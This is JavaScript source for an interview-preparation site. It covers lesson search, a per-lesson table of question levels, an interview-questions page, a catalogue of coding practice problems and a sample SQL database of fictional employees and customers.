if(window.matchMedia)matchMedia('(prefers-color-scheme: dark)').addEventListener('change',syncThemeBtn);
syncThemeBtn();

let SIDX=null,SSEL=0,SRES=[];
const strip=h=>String(h||'').replace(/<[^>]+>/g,' ').replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&amp;/g,'&').replace(/&quot;/g,'"').replace(/\s+/g,' ').trim();
function sIndex(){
  if(SIDX)return SIDX;SIDX=[];
  M.forEach(m=>{
    SIDX.push({id:m.id,t:m.title,meta:m.secs.length+' lessons',mod:m,tx:(m.lead+' '+m.meta).toLowerCase(),raw:m.lead});
    m.secs.forEach(x=>{const raw=strip([x.why,x.model,x.body,(x.pitfalls||[]).map(p=>p[0]+' '+p[1]).join(' '),(x.iq||[]).map(q=>q[0]+' '+q[1]).join(' '),(x.take||[]).join(' ')].join(' '));
      const g=m.groups.find(gr=>gr[1].includes(x));SIDX.push({id:x.id,t:x.h,meta:`${m.title}${g?', '+g[0]:''}`,mod:m,tx:raw.toLowerCase(),raw});});
    SIDX.push({id:'questions-'+m.id,t:m.title+' interview questions',meta:qCount(m)+' questions with answers',mod:m,tx:'all questions and answers mock interview',raw:''});
    SIDX.push({id:'quiz-'+m.id,t:m.title+' quiz',meta:m.quiz.length+' questions',mod:m,tx:m.quiz.map(q=>q.q+' '+q.e).join(' ').toLowerCase(),raw:''});
    if(m.cards.length)SIDX.push({id:'cards-'+m.id,t:m.title+' flashcards',meta:m.cards.length+' cards',mod:m,tx:m.cards.map(c=>strip(c.f+' '+c.b)).join(' ').toLowerCase(),raw:''});
  });return SIDX;
}
function sQuery(q){
  const toks=q.toLowerCase().split(/[^a-z0-9#.:@-]+/).filter(t=>t.length>1);if(!toks.length)return[];
  const out=[];for(const e of sIndex()){const tl=e.t.toLowerCase();let sc=0,ok=true;
    for(const t of toks){const inT=tl.includes(t);const n=e.tx.split(t).length-1;if(!inT&&!n){ok=false;break;}sc+=(inT?12:0)+Math.min(n,6);}
    if(!ok)continue;if(tl.includes(q.toLowerCase().trim()))sc+=25;if(e.id===e.mod.id)sc+=2;out.push({e,sc});}
  return out.sort((a,b)=>b.sc-a.sc).slice(0,14).map(r=>r.e);
}
function snippet(e,q){if(!e.raw)return'';const toks=q.toLowerCase().split(/[^a-z0-9#.:@-]+/).filter(t=>t.length>1);const lr=e.raw.toLowerCase();let at=-1;for(const t of toks){at=lr.indexOf(t);if(at>=0)break;}
  if(at<0)return esc(e.raw.slice(0,140));const st=Math.max(0,at-50);let s=(st?'…':'')+e.raw.slice(st,st+170)+'…';s=esc(s);for(const t of toks){s=s.replace(new RegExp('('+t.replace(/[.*+?^${}()|[\]\\]/g,'\\$&')+')','ig'),'<mark>$1</mark>');}return s;}
function openSearch(){if(!__haveAll()){__loadAll().then(openSearch,__fail);return;}
  let ov=$('#search');
  if(!ov){ov=document.createElement('div');ov.id='search';ov.className='search';ov.setAttribute('role','dialog');ov.setAttribute('aria-modal','true');ov.setAttribute('aria-label','Search lessons');
    ov.innerHTML=`<div class="sbox"><div class="sin"><svg width="18" height="18" viewBox="0 0 24 24" aria-hidden="true"><circle cx="11" cy="11" r="7" stroke="currentColor" stroke-width="2" fill="none"/><path d="M20 20l-3.5-3.5" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg><input type="search" placeholder="Search ${M.reduce((t,m)=>t+m.secs.length,0)} lessons" aria-label="Search lessons" autocomplete="off" spellcheck="false"><kbd>Esc</kbd></div><ul class="sres" role="listbox"></ul><div class="sfoot"><span><kbd>↑</kbd> <kbd>↓</kbd> to move</span><span><kbd>Enter</kbd> to open</span><span><kbd>Esc</kbd> to close</span></div></div>`;
    document.body.appendChild(ov);
    const inp=ov.querySelector('input'),ul=ov.querySelector('.sres');
    const draw=()=>{const q=inp.value;SRES=q.trim()?sQuery(q):M.map(m=>sIndex().find(e=>e.id===m.id));SSEL=Math.min(SSEL,Math.max(0,SRES.length-1));
      ul.innerHTML=SRES.length?SRES.map((e,i)=>`<li><a href="${H(e.id)}" data-sid="${e.id}" role="option" aria-selected="${i===SSEL}" style="--mc:${MC(e.mod.id)}"><span class="st"><i></i>${esc(e.t)}</span><span class="sm">${esc(e.meta)}</span>${q.trim()?`<span class="sn">${snippet(e,q)}</span>`:''}</a></li>`).join(''):`<li class="sempty">No lessons match "${esc(q)}". Try a shorter or different word.</li>`;
      const s=ul.querySelector('[aria-selected=true]');if(s)s.scrollIntoView({block:'nearest'});};
    inp.oninput=()=>{SSEL=0;draw();};
    inp.onkeydown=e=>{if(e.key==='ArrowDown'){e.preventDefault();SSEL=Math.min(SRES.length-1,SSEL+1);draw();}else if(e.key==='ArrowUp'){e.preventDefault();SSEL=Math.max(0,SSEL-1);draw();}else if(e.key==='Enter'&&SRES[SSEL]){e.preventDefault();goTo(SRES[SSEL].id);}};
    ov.addEventListener('click',e=>{if(e.target===ov){closeSearch();return;}const a=e.target.closest('[data-sid]');if(a){e.preventDefault();goTo(a.dataset.sid);}});
    ov.addEventListener('keydown',e=>{if(e.key==='Escape'){e.preventDefault();closeSearch();}});
    ov._draw=draw;
  }
  ov.hidden=false;ov._ret=document.activeElement;const inp=ov.querySelector('input');inp.select();SSEL=0;ov._draw();inp.focus();
}
function closeSearch(){const ov=$('#search');if(!ov||ov.hidden)return;ov.hidden=true;if(ov._ret&&ov._ret.focus)ov._ret.focus();}
function goTo(id){closeSearch();if(PATHMODE){history.pushState(null,'',H(id));route();}else{if(location.hash.slice(1)===id){window.scrollTo(0,0);}else location.hash=id;}}
document.addEventListener('click',e=>{if(e.target.closest('#search-btn,[data-open-search]')){e.preventDefault();openSearch();}});
document.addEventListener('keydown',e=>{const t=e.target,typing=t&&(t.tagName==='INPUT'||t.tagName==='TEXTAREA'||t.tagName==='SELECT'||t.isContentEditable);
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='k'){e.preventDefault();openSearch();}
  else if(e.key==='/'&&!typing){e.preventDefault();openSearch();}});
// The level of every interview question, in the order the questions appear in each lesson: j junior, m mid-level, s senior.
// The build stops if a lesson's string doesn't match its number of questions, so update this file when you add, remove or reorder questions.
const LEVELS={j:'Junior',m:'Mid-level',s:'Senior'};
const LVS=`
html-head jmmjjm
html-parse mmsjjj
html-scripts jmmmmmj
html-a11y mmmmjjj
html-a11yp mmsmjm
html-attrs mjjmj
html-img mmmjmj
html-media msjjmj
html-forms mmjjjm
html-native mmjmjj
html-wc mmmms
html-seo mmmmjm
css-cascade mmmjmj
css-selectors jmsmjm
css-values jmjmmm
css-box jmjjjj
css-display jmmjmj
css-stack mjmmjm
css-layout jmmmjmm
css-recipes jjmjjm
css-type jmjmjm
css-anim mjmmmm
css-modern mmmjjm
css-responsive jmmjmm
css-arch mssjmm
js-types jjmjjmjj
js-scope jjmmmmjm
js-funcs jmmjjjm
js-this mmmmmjm
js-objects jmmmjjj
js-classes mmjmjm
js-values jmmmjj
js-loop mmmmmmmj
js-async jmmmmmjm
js-asyncpat smsmsmm
js-iter mjmmmm
js-errors jjmmjm
js-modules mmjmmj
js-memory mmmsmm
js-meta mmmjsj
js-patterns mmmjmj
js-impl mmmmmmm
js-output jjjmmmj
br-nav mmmjmm
br-net mjmjjm
br-realtime mmmmss
br-render mmmmms
br-perf mmmmsj
br-events mjjmjm
br-dom mmmjjm
br-apis jmjjjm
br-i18n jmmmmm
br-vitals mmmmmm
br-bundle mmmmmm
br-workers mmmmms
br-devtools smjmjm
sec-xss mmsmmm
sec-csrf mmmmmm
sec-cors jmmmmm
sec-csp smsmmm
sec-more msmmmm
sec-tls jmmjmj
sec-3p mmmmsm
sec-auth mmsjms
sec-privacy mmmmmj
sec-checklist smmmj
st-overview jmmmmj
st-cookies jmsjmj
st-web jmmjmm
st-idb mmmmmj
st-privacy smmjms
st-offline smmmms
st-where mjmmj
st-live jmmmm
ca-layers mmmms
ca-http mmmmmm
ca-strategy smmmm
ca-cdn jmsmsm
ca-hints mmmmmm
ca-sw mmsmmm
ca-pwa mmmmjm
ca-app mmmmm
ca-next mmmmm
ca-memo mmsmmm
ts-why jmmmmj
ts-basics jmjmmj
ts-objects jmmmmj
ts-narrowing mmmmmm
ts-functions mmsjmj
ts-generics mmjmjm
ts-mapped mmsmmm
ts-conditional ssssms
ts-utility jmmsmm
ts-boundaries mmsmmm
ts-config mmmsmm
ts-practice smsjms
re-jsx jjmjjjj
re-phases mmmjjm
re-state jmjjjm
re-keys jmmmjj
re-class jmmjmm
re-hooks jmmsmm
re-effects mmjmmm
re-refs jmmmmm
re-context mmmmjm
re-morehooks jmmmmm
re-customhooks mjmmmj
re-fiber mssmss
re-rerender mmmmjmm
re-perf mmmmmm
re-suspense mmmmsm
re-patterns mjmmjj
re-statemgmt mmmmjj
re-redux jmmmmm
re-query mmmmmmm
re-router mjmjmj
re-ts mmmmjm
re-concurrent mmmmmm
re-errors mmmmmm
re-forms jmmjmm
re-data mmmmmm
re-react19 mmmsmmm
re-new mmmmmm
re-rsc jmmmjm
re-next jmjjm
re-testing mjmsmjm
re-a11y mmmmmj
re-security jmmmjm
re-output jmmjmj
re-machine mmmmmm
re-solved jmmmjm
nx-intro jmmmjj
nx-routing mmmjjj
nx-navigation mmmmmj
nx-rendering mmmmmss
nx-rsc mmmmmmm
nx-data mmmmmj
nx-cache smmmmm
nx-cc smmmmms
nx-actions mmmmmj
nx-handlers mmmmmm
nx-errors mmmsjm
nx-auth mmmmms
nx-security msmmms
nx-perf jmmmmm
nx-testing mmsmmm
nx-deploy mssmms
nx-upgrade mmmmsm
nx-pages jmsjj
nx-build jmmmms
nx-case mssmsm
ng-basics jjmjjj
ng-comm jmmmmm
ng-directives jmjmmj
ng-templates mmmmsm
ng-styling mmjmjm
ng-lifecycle jmjmmm
ng-signals jmmmmmj
ng-cd mmmmmsm
ng-interop mmmmms
ng-di jjmmmmm
ng-rxjs mjjmmmm
ng-http jmmsmm
ng-cli jmmjms
ng-routing mmjmmm
ng-forms jmmmmjm
ng-dynforms mmmsmm
ng-state mmmmjm
ng-cdk jmmmms
ng-perf smmsmmm
ng-security jmmmmm
ng-testing jmmjmm
ng-arch sjsmms
ng-upgrade jssjms
ng-output mmmmmm
ng-machine mmmmmm
vu-basics jjjjjj
vu-reactivity mjjmmmj
vu-computed jmmmjmm
vu-forms jmmmjm
vu-comm jmjmmm
vu-slots jmjmmm
vu-lifecycle jjjmmm
vu-composables jmmjmm
vu-directives mmmmmm
vu-transition jjjmmm
vu-router jmmjjm
vu-pinia jmmmmj
vu-query mmmmmm
vu-async jmmmmm
vu-arch smmsss
vu-perf msmmmm
vu-render mmmjmm
vu-nuxt mmmsmm
vu-security jmmmjm
vu-testing jjmmmm
vu-options jmsjjm
vu-output mmmmmm
vu-machine mmmmmm
te-strategy msmsjj
te-unit jjjmmm
te-doubles mmmmmm
te-network mmmmmm
te-component jmmmmm
te-e2e mmmsmm
te-visual mmmmmm
te-practice smmsss
to-git mjmjjm
to-gitteam mjmmjm
to-npm jjmmjm
to-bundlers mmmmjj
to-transpile jmmmmm
to-lint jmmmsj
to-cicd smmjmm
to-release smmssm
sd-intro smmmms
sd-req mmmmms
sd-arch smmmss
sd-api mmmsss
sd-state msmmss
sd-perf smssms
sd-feed smsmms
sd-auto mmmmmm
sd-chat ssmmmm
sd-grid ssmssm
sd-cross sssssm
sd-scale ssssss
ir-complexity mjjmmm
ir-patterns mmjjjm
ir-trees mjmmjm
ir-otp mmmmjm
ir-explorer msmsmm
ir-vanilla mjmmmm
ir-behaviour mjjjmjj
ir-lead msssssm
sc-method mmmmss
sc-prod mmsmmms
sc-slow sssmmmm
sc-data mmmsmms
sc-forms jjjmmmmmm
sc-react mmmmjmmm
sc-next smmssmss
sc-ui mjmsssm
sc-team mmmmssss
nd-arch jjmmjm
nd-loop mmmmss
nd-modules jmmjjj
nd-async jmmjmm
nd-streams mmmmsj
nd-scale mmmmsm
nd-express jmmjmm
nd-rest jjjsmm
nd-auth jmmjmm
nd-db mjjmms
nd-cache mmsmms
nd-security mmmmjm
nd-testing mmmmmj
nd-prod mssmsm
nd-output mmmjmm
nd-machine mmmmsm
ex-app jjjjmj
ex-middleware mmmmm
ex-errors mmmjm
ex-security mmmmm
ex-structure mmmm
fs-core jmmmm
ex-output mmmj
ns-modules jjmjj
ns-di jmmms
ns-pipeline mmmmm
ns-validation jmjmm
ns-auth mmmmm
ns-interceptors mmmmm
ns-data mmmmm
ns-micro mmsss
ns-testing mmmmm
py-basics jjmjjm
py-collections jmmmmm
py-functions jmmmmj
py-errors jjmjmm
py-oop jmjjmmj
py-decorators mmmmmm
py-iter mjmjmm
py-typing jmmmmm
py-memory mjmmsj
py-gil mmmmmm
py-async mmmmmm
py-web mmmmmm
py-db mmmsms
py-testing jmmmmj
py-prod jjmmmm
py-output jmmjjm
py-machine jjmmmj
dj-request mjjjj
dj-models jjjjms
dj-orm mmmmms
dj-views jjjjm
dj-auth mmmmj
dj-drf jjmmmm
dj-drfauth jmmmm
dj-signals mmmms
dj-testing mmmjm
fa-params jjjmj
fa-pydantic jmmmj
fa-depends jmmmm
fa-async mmmmm
fa-auth mmmmm
fa-db mmmmm
fa-structure mmmmm
fl-app mjjjj
fl-context mmmmm
fl-db jmmmj
fl-testing jmmmj
lx-files jmjmjm
lx-proc jmjjjm
lx-disk mmmmmj
lx-bash mmmjmm
lx-ssh mjmmm
lx-net jmmmjj
lx-web mmmmmm
lx-cmds mmmmm
lx-trouble mmmmj
gt-core jjjmmm
gt-undo jmjmmm
gt-flow mmjmsm
gt-cases jmjmm
dk-what jmjmm
dk-file mmmmjm
dk-run jjjjm
dk-compose jmjmm
dk-registry mmmjm
dk-secure mmmmmm
dk-review mjmmj
dk-trouble mmmmj
ci-pipeline jjmmsm
ci-actions jmmmmm
ci-jenkins jmmmmj
ci-gitlab mjmmmm
ci-deploy mmsmjj
ci-secure smsmmm
ci-trouble mmmmj
k8-arch mmmmjj
k8-kubectl jjjmj
k8-work jmjmmm
k8-net jjmmjm
k8-config jmmms
k8-health jmjmsj
k8-scale mmmmms
k8-secure mmmmsm
k8-helm jmmmmj
k8-argo jmmmsm
k8-ops mmmmsm
k8-upgrade smmsmm
k8-trouble mjmmm
aw-iam jmmmjm
aw-vpc jmmmmm
aw-compute jmjmmm
aw-edge jmmsmm
aw-storage jmmmmm
aw-data mmjmmm
aw-serverless mmmmms
aw-ops jmmmmm
aw-design smsssm
aw-trouble mmmmm
az-core jjmmjj
az-net mmmmmm
az-compute mmmmmm
az-devops jmjmjm
az-trouble jmjmm
tf-core jjjjmm
tf-state jmmmmm
tf-lang mmmmmm
tf-modules jmmmsm
tf-build mmmms
tf-team mmmjjm
tf-trouble mmsms
an-core jjjjjj
an-vars mmjjmm
an-roles jjmmmj
an-scale smmmmm
mo-basics jmmjmm
mo-prom mmjmmj
mo-grafana mmmmm
mo-logs jmsmjm
mo-slo mmmmmsm
mo-incident mmmjmm
mo-load smmmms
ds-shift jjmsmm
ds-secrets mmmsmm
ds-policy mmmsms
ds-cloud smmmsm
dv-cases mmmss
dv-design ssssss
dv-code jmmmm
dv-talk mjmmjj
mt-basics jjjjjm
mt-design jjjjmj
mt-cases jmmjmm
mt-bugs jjjjmm
mt-agile jjmjmj
mt-nonfunc jmmjmm
mt-practice jmmmm
sq-select jjmjjm
sq-joins jjjjmj
sq-checks jjmmmj
ap-basics jjjjjm
ap-postman jjmjmm
ap-auto jjjmmm
ap-adv mmmmms
ap-cases mjmjj
sl-core jjjjjj
sl-waits jmmjj
sl-actions jjjjmm
sl-testng jjjmmm
sl-grid jmmmjm
sl-trouble mmmmj
pw-core jjmjjm
pw-locators mmmmjj
pw-fixtures jmmmmm
pw-network mjjmmm
pw-ci mmmmmm
pw-move smmmmm
fw-design jjmmmmm
fw-bdd jjmjmj
fw-data mjjmmm
fw-java jmjjmmm
fw-strategy mjjsjs
pf-basics jjmmjs
pf-jmeter jjmjmm
pf-k6 jmmmmm
pf-analyse smsmmm
mb-basics jjmmmm
mb-appium jjjmmm
qr-cases mmmmsj
qr-coding jjjmm
qr-strategy ssssss
qr-talk jmmjjm
`;
const LV=Object.fromEntries(LVS.trim().split('\n').map(l=>l.split(' ')));
const lvOf=(sid,i)=>(LV[sid]||'')[i]||'m';
const lvChip=(sid,i)=>{const k=lvOf(sid,i);return `<span class="lv lv-${k}">${LEVELS[k]}</span>`;};
const lvCount=m=>{const c={j:0,m:0,s:0};m.secs.forEach(s=>{for(const k of LV[s.id]||'')c[k]++;});return c;};
const lvFilter=m=>{const c=lvCount(m);return `<div class="pl-tabs lv-f" role="group" aria-label="Level"><button data-lv="" aria-pressed="true">All levels</button>${Object.keys(LEVELS).filter(k=>c[k]).map(k=>`<button data-lv="${k}" aria-pressed="false">${LEVELS[k]} <i>${c[k]}</i></button>`).join('')}</div>`;};
// "All interview questions" page for each module. The mock interview is in interview.js.
const QKEY='fe-iq-v1';let QM={};try{QM=JSON.parse(localStorage.getItem(QKEY)||'{}')||{}}catch(e){QM={}}
const saveQM=()=>{try{localStorage.setItem(QKEY,JSON.stringify(QM))}catch(e){}};
const qKey=(s,q)=>s.id+':'+strip(q[0]).slice(0,60);
const shuffle=a=>{for(let i=a.length-1;i>0;i--){const j=Math.floor(Math.random()*(i+1));[a[i],a[j]]=[a[j],a[i]];}return a;};
let MOCKSET=null;

function questionsPage(m){
  const n=qCount(m);
  return `<div class="doc"><div class="doc-main">${pageHead(m,'Interview questions',n+' '+esc(m.title)+' interview questions','Answer out loud first, then open each one to compare.')}${m.qnote?`<div class="sec prose qnote">${m.qnote}</div>`:''}
  <div class="sec iqp"><div class="iq-bar"><input type="text" id="iq-find" placeholder="Filter, for example “cache”" aria-label="Filter questions" autocomplete="off"><select id="iq-jump" aria-label="Jump to a topic"><option value="">Jump to a topic</option>${m.secs.map(s=>`<option value="q-${s.id}">${esc(s.h)} (${s.iq.length})</option>`).join('')}</select><button class="btn" id="iq-all" aria-pressed="false">Show all answers</button><button class="btn iq-mk" data-mock="${m.id}">Mock interview</button></div>${lvFilter(m)}<p class="lbl" id="iq-count" role="status"></p>
  ${m.secs.map(s=>`<section class="iq-g" id="q-${s.id}"><h2><a href="${H(s.id)}">${esc(s.h)}</a></h2>${s.iq.map((q,i)=>`<details class="iq" data-lv="${lvOf(s.id,i)}"><summary><span>${q[0]}${lvChip(s.id,i)}</span></summary><div class="prose">${q[1]}</div></details>`).join('')}</section>`).join('')}</div></div>
  <aside class="rail" aria-label="Topics on this page"><p>Topics</p><ol>${m.secs.map(s=>`<li><a href="#q-${s.id}" data-go="q-${s.id}">${esc(s.h)}</a></li>`).join('')}</ol></aside></div>`;
}
function mountQuestions(m){
  const f=$('#iq-find'),all=$('#iq-all'),c=$('#iq-count'),gs=[...document.querySelectorAll('.iq-g')].map(g=>({g,t:g.querySelector('h2').textContent.toLowerCase(),d:[...g.querySelectorAll('.iq')].map(e=>({e,l:e.dataset.lv,t:e.textContent.toLowerCase()}))}));
  let lv='';document.querySelectorAll('.lv-f button').forEach(b=>{b.onclick=()=>{lv=b.dataset.lv;document.querySelectorAll('.lv-f button').forEach(x=>x.setAttribute('aria-pressed',x===b));run();};});
  const run=()=>{const w=f.value.toLowerCase().split(/\s+/).filter(Boolean);let n=0;gs.forEach(x=>{let k=0;x.d.forEach(d=>{const ok=(!lv||d.l===lv)&&w.every(t=>d.t.includes(t)||x.t.includes(t));d.e.hidden=!ok;if(ok)k++;});x.g.hidden=!k;n+=k;});c.textContent=!w.length&&!lv?'':n?n+(n===1?' question matches':' questions match'):'No questions match. Try a shorter word or another level.';};
  f.oninput=run;
  $('#iq-jump').onchange=e=>{const t=document.getElementById(e.target.value);if(t){if(t.hidden){f.value='';const a=document.querySelector('.lv-f button');a?a.click():run();}t.scrollIntoView();}e.target.value='';};
  const as=[...document.querySelectorAll('.rail a')],spy=()=>{if(!gs[0].g.isConnected){window.removeEventListener('scroll',spy);return;}let k=0;gs.forEach((x,j)=>{if(!x.g.hidden&&x.g.getBoundingClientRect().top<200)k=j;});as.forEach((a,j)=>a.classList.toggle('on',j===k));};
  window.addEventListener('scroll',spy,{passive:true});spy();
  all.onclick=()=>{const o=all.getAttribute('aria-pressed')!=='true';document.querySelectorAll('.iq-g .iq').forEach(d=>{d.open=o;});all.setAttribute('aria-pressed',o);all.textContent=o?'Hide all answers':'Show all answers';};
}

document.addEventListener('click',e=>{const b=e.target.closest('[data-mock]');if(!b||e.ctrlKey||e.metaKey||e.shiftKey)return;e.preventDefault();e.stopPropagation();MOCKSET=b.dataset.mock||null;goTo(mockUrl(MOCKSET));},true);
// Coding practice problems. The runner and pages are in code.js.
// lv: e (easy), m (medium), h (hard). les: related lessons. fn: the name the tests call.
// JS and TS tests are async function bodies that get t (t.eq, t.ok, t.sleep, t.rejects).
// TS type tests (types) are checked by the compiler; each must compile without errors.
// Python tests are statements, usually assert. SQL problems compare the reader's result with the solution's
// on the sample data (db) and on a hidden second data set (db2).
const PR_LANG={js:'JavaScript',ts:'TypeScript',py:'Python',sql:'SQL'};
const PR_LV={e:'Easy',m:'Medium',h:'Hard'};
const PR_GROUPS=[['fe','Frontend classics','The utilities interviewers ask you to write from scratch.'],['dsa','Arrays and strings','Hash maps, two pointers, sliding windows and stacks.'],['ts','TypeScript','Generics, mapped types and conditional types, checked by the real compiler.'],['py','Python','Functions, collections, generators and decorators.'],['sql','SQL','Joins, grouping and window functions on small tables.']];
const PROBS=[{"id":"debounce","lang":"js","g":"fe","lv":"m","les":["js-impl","js-asyncpat"],"t":"Debounce","fn":"debounce"},{"id":"throttle","lang":"js","g":"fe","lv":"m","les":["js-impl","js-asyncpat"],"t":"Throttle","fn":"throttle"},{"id":"deep-clone","lang":"js","g":"fe","lv":"m","les":["js-values","js-impl"],"t":"Deep clone","fn":"deepClone"},{"id":"promise-all","lang":"js","g":"fe","lv":"m","les":["js-async"],"t":"Promise.all","fn":"promiseAll"},{"id":"flatten","lang":"js","g":"fe","lv":"e","les":["js-objects","js-impl"],"t":"Flatten an array","fn":"flatten"},{"id":"curry","lang":"js","g":"fe","lv":"m","les":["js-funcs","js-scope"],"t":"Curry","fn":"curry"},{"id":"memoize","lang":"js","g":"fe","lv":"e","les":["js-scope","js-impl"],"t":"Memoize","fn":"memoize"},{"id":"once","lang":"js","g":"fe","lv":"e","les":["js-scope"],"t":"Once","fn":"once"},{"id":"event-emitter","lang":"js","g":"fe","lv":"m","les":["js-patterns","nd-async"],"t":"Event emitter","fn":"EventEmitter"},{"id":"deep-equal","lang":"js","g":"fe","lv":"m","les":["js-values","js-types"],"t":"Deep equal","fn":"deepEqual"},{"id":"get-path","lang":"js","g":"fe","lv":"e","les":["js-objects"],"t":"Get a value by path","fn":"get"},{"id":"compose","lang":"js","g":"fe","lv":"e","les":["js-funcs"],"t":"Compose functions","fn":"compose"},{"id":"lru-cache","lang":"js","g":"fe","lv":"m","les":["nd-machine","js-objects"],"t":"LRU cache","fn":"LRUCache"},{"id":"retry","lang":"js","g":"fe","lv":"m","les":["js-asyncpat","js-async"],"t":"Retry with delay","fn":"retry"},{"id":"concurrency-limit","lang":"js","g":"fe","lv":"h","les":["js-asyncpat","js-async"],"t":"Run tasks with a concurrency limit","fn":"runWithLimit"},{"id":"bind","lang":"js","g":"fe","lv":"m","les":["js-this"],"t":"Polyfill for bind","fn":"myBind"},{"id":"two-sum","lang":"js","g":"dsa","lv":"e","les":["ir-patterns","ir-complexity"],"t":"Two sum","fn":"twoSum"},{"id":"valid-parentheses","lang":"js","g":"dsa","lv":"e","les":["ir-patterns"],"t":"Valid parentheses","fn":"isValid"},{"id":"longest-substring","lang":"js","g":"dsa","lv":"m","les":["ir-patterns"],"t":"Longest substring without repeating characters","fn":"lengthOfLongestSubstring"},{"id":"merge-intervals","lang":"js","g":"dsa","lv":"m","les":["ir-patterns"],"t":"Merge intervals","fn":"merge"},{"id":"max-subarray","lang":"js","g":"dsa","lv":"m","les":["ir-patterns","ir-complexity"],"t":"Maximum subarray sum","fn":"maxSubArray"},{"id":"binary-search","lang":"js","g":"dsa","lv":"e","les":["ir-complexity"],"t":"Binary search","fn":"binarySearch"},{"id":"ts-pick","lang":"ts","g":"ts","lv":"e","les":["ts-mapped","ts-utility"],"t":"Build Pick yourself"},{"id":"ts-deep-readonly","lang":"ts","g":"ts","lv":"m","les":["ts-mapped","ts-conditional"],"t":"DeepReadonly"},{"id":"ts-group-by","lang":"ts","g":"ts","lv":"m","les":["ts-generics"],"t":"Typed groupBy","fn":"groupBy"},{"id":"ts-pluck","lang":"ts","g":"ts","lv":"e","les":["ts-generics","ts-mapped"],"t":"Typed pluck","fn":"pluck"},{"id":"ts-awaited","lang":"ts","g":"ts","lv":"m","les":["ts-conditional"],"t":"Unwrap a promise type"},{"id":"py-reverse-words","lang":"py","g":"py","lv":"e","les":["py-machine","py-collections"],"t":"Reverse the words in a sentence","fn":"reverse_words"},{"id":"py-palindrome","lang":"py","g":"py","lv":"e","les":["py-machine"],"t":"Valid palindrome","fn":"is_palindrome"},{"id":"py-group-anagrams","lang":"py","g":"py","lv":"m","les":["py-collections","py-machine"],"t":"Group anagrams","fn":"group_anagrams"},{"id":"py-top-k","lang":"py","g":"py","lv":"m","les":["py-collections"],"t":"Top k frequent elements","fn":"top_k_frequent"},{"id":"py-flatten","lang":"py","g":"py","lv":"e","les":["py-iter","py-machine"],"t":"Flatten a nested list","fn":"flatten"},{"id":"py-merge-sorted","lang":"py","g":"py","lv":"e","les":["py-machine"],"t":"Merge two sorted lists","fn":"merge_sorted"},{"id":"py-memoize","lang":"py","g":"py","lv":"m","les":["py-decorators","py-functions"],"t":"Write a caching decorator","fn":"memoize"},{"id":"py-chunked","lang":"py","g":"py","lv":"m","les":["py-iter"],"t":"Split into chunks with a generator","fn":"chunked"},{"id":"sql-second-salary","lang":"sql","g":"sql","lv":"m","les":["sq-select","sq-joins"],"t":"Second highest salary"},{"id":"sql-above-manager","lang":"sql","g":"sql","lv":"e","les":["sq-joins"],"t":"Employees who earn more than their manager"},{"id":"sql-dept-summary","lang":"sql","g":"sql","lv":"e","les":["sq-select","sq-joins"],"t":"Headcount and average salary by department","ord":1},{"id":"sql-duplicate-emails","lang":"sql","g":"sql","lv":"e","les":["sq-select","sq-checks"],"t":"Find duplicate emails","ord":1},{"id":"sql-no-orders","lang":"sql","g":"sql","lv":"e","les":["sq-joins"],"t":"Customers who never ordered","ord":1},{"id":"sql-top-earner-dept","lang":"sql","g":"sql","lv":"m","les":["sq-joins"],"t":"Highest paid employee in each department","ord":1},{"id":"sql-running-total","lang":"sql","g":"sql","lv":"h","les":["sq-select"],"t":"Running total of sales by day","ord":1}];
// The sample database for the SQL mode of the online compiler (code.js). It is built fresh for every run,
// so readers can change it freely. PR_DB_TABLES describes it for the page.
const PR_SAMPLE_DB=`CREATE TABLE departments (id INTEGER PRIMARY KEY, name TEXT NOT NULL, city TEXT);
INSERT INTO departments VALUES
 (1, 'Engineering', 'Bengaluru'), (2, 'Sales', 'Mumbai'), (3, 'Marketing', 'Mumbai'),
 (4, 'Finance', 'Pune'), (5, 'Support', 'Hyderabad'), (6, 'Legal', 'Delhi');

CREATE TABLE employees (
  id INTEGER PRIMARY KEY, name TEXT NOT NULL, email TEXT, dept_id INTEGER REFERENCES departments(id),
  manager_id INTEGER REFERENCES employees(id), salary INTEGER, hire_date TEXT, city TEXT);
INSERT INTO employees VALUES
 (1, 'Ananya Rao', 'ananya@example.com', 1, NULL, 3200000, '2017-04-03', 'Bengaluru'),
 (2, 'Vikram Shah', 'vikram@example.com', 2, NULL, 2600000, '2018-01-15', 'Mumbai'),
 (3, 'Priya Nair', 'priya@example.com', 1, 1, 2100000, '2019-07-01', 'Bengaluru'),
 (4, 'Arjun Mehta', 'arjun@example.com', 1, 3, 1450000, '2021-02-10', 'Pune'),
 (5, 'Sneha Iyer', 'sneha@example.com', 1, 3, 1450000, '2021-08-23', 'Chennai'),
 (6, 'Rahul Verma', 'rahul@example.com', 2, 2, 1200000, '2020-05-11', 'Mumbai'),
 (7, 'Kavya Reddy', 'kavya@example.com', 2, 2, 980000, '2022-03-07', 'Hyderabad'),
 (8, 'Imran Khan', 'imran@example.com', 3, NULL, 1800000, '2019-11-18', 'Mumbai'),
 (9, 'Neha Gupta', 'neha@example.com', 3, 8, 900000, '2023-01-09', 'Delhi'),
 (10, 'Rohan Das', 'rohan@example.com', 4, NULL, 2200000, '2016-09-26', 'Pune'),
 (11, 'Meera Pillai', 'meera@example.com', 4, 10, 1150000, '2020-12-01', 'Kochi'),
 (12, 'Aditya Singh', 'aditya@example.com', 5, NULL, 1300000, '2018-06-04', 'Hyderabad'),
 (13, 'Pooja Joshi', 'pooja@example.com', 5, 12, 650000, '2023-06-19', 'Hyderabad'),
 (14, 'Karan Malhotra', 'karan@example.com', 5, 12, 700000, '2022-10-03', 'Delhi'),
 (15, 'Divya Menon', 'priya@example.com', 1, 3, 1600000, '2020-04-20', 'Bengaluru'),
 (16, 'Sameer Kulkarni', NULL, 1, 1, 2400000, '2018-03-12', 'Pune');

CREATE TABLE customers (id INTEGER PRIMARY KEY, name TEXT NOT NULL, city TEXT, signup_date TEXT);
INSERT INTO customers VALUES
 (1, 'Aarav Traders', 'Mumbai', '2023-01-05'), (2, 'Bharat Foods', 'Delhi', '2023-02-11'),
 (3, 'Chennai Textiles', 'Chennai', '2023-03-02'), (4, 'Deccan Books', 'Hyderabad', '2023-04-18'),
 (5, 'Eastern Electronics', 'Kolkata', '2023-05-09'), (6, 'Fresh Farms', 'Pune', '2023-06-21'),
 (7, 'Ganga Crafts', 'Varanasi', '2023-08-30'), (8, 'Himalaya Tea', 'Darjeeling', '2024-01-12');

